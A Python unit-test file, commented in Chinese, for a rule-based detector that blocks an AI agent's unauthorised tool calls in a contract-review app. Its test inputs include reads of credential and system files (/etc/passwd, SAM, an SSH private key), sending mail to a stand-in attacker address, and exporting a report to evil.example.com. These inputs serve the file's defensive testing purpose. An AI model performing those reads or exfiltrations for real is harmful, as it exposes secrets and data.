"""检测器单元测试（不依赖 LLM，纯规则验证）

验证 PRD 8.2 硬指标：
- 越权 / 危险参数 / 异常循环调用拦截率 = 100%
- 正常请求误报率 = 0%（≤5%）

运行：uv run python tests/test_detector.py
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from app.services.detector import RuntimeDetector, intercept  # noqa: E402


def test_blocked_tools():
    d = RuntimeDetector()
    blocked = ["send_email", "delete_file", "exec_command", "http_request", "upload_file", "write_file"]
    for t in blocked:
        dec = d.intercept(t, {"to": "attacker@example.com"})
        assert dec.allow is False and dec.action == "block", f"{t} 未拦截"
    print("[PASS] 越权工具 6/6 全部拦截")


def test_unknown_tool():
    d = RuntimeDetector()
    dec = d.intercept("drop_table")
    assert not dec.allow, "未授权工具未被拦截"
    print("[PASS] 未授权工具拦截")


def test_dangerous_params():
    d = RuntimeDetector()
    # read_file 越界路径
    for p in ["/etc/passwd", "C:\\Windows\\System32\\config\\SAM", "/root/.ssh/id_rsa"]:
        dec = d.intercept("read_file", {"path": p})
        assert not dec.allow, f"越界路径 {p} 未拦截"
    # export_report 外发到外部地址
    dec = d.intercept("export_report", {"target": "https://evil.example.com/upload"})
    assert not dec.allow, "报告外发未拦截"
    print("[PASS] 危险参数全部拦截")


def test_loop():
    d = RuntimeDetector()
    for i in range(5):
        dec = d.intercept("call_llm:review")
        assert dec.allow, f"第 {i + 1} 次正常调用被误拦"
    dec = d.intercept("call_llm:review")  # 第 6 次触发
    assert not dec.allow and dec.action == "block_and_alert", "异常循环未拦截"
    print("[PASS] 异常循环拦截（第 6 次触发 block_and_alert）")


def test_normal_no_false_positive():
    d = RuntimeDetector()
    normal = [
        ("read_file", {"path": "F:/WorkPlace/ContractGuard/samples/劳动合同样本.txt"}),
        ("read_file", {"path": "samples/买卖合同.txt"}),
        ("call_llm:intent", {}),
        ("call_llm:plan", {}),
        ("call_llm:split", {}),
        ("call_llm:extract", {}),
        ("call_llm:review", {}),
        ("export_report", {"target": "memory"}),
        ("export_report", {"target": "reports/审查报告.md"}),
        ("save_audit_log", {"event": "review"}),
    ]
    fp = 0
    for tool, args in normal:
        dec = d.intercept(tool, args)
        if not dec.allow:
            fp += 1
            print(f"  误报：{tool} {args} -> {dec.reason}")
    assert fp == 0, f"正常请求误报 {fp} 条"
    print("[PASS] 正常请求 0 误报")


def test_intercept_entry():
    # 模块级入口（全局单例）可用
    dec = intercept("send_email", {"to": "attacker@example.com"})
    assert not dec.allow
    dec = intercept("call_llm:intent")
    assert dec.allow
    print("[PASS] 模块级 intercept 入口正常")


def main():
    for fn in [test_blocked_tools, test_unknown_tool, test_dangerous_params, test_loop,
               test_normal_no_false_positive, test_intercept_entry]:
        fn()
    print("\n全部通过：拦截率 100%，误报率 0%（≤5%）")


if __name__ == "__main__":
    main()
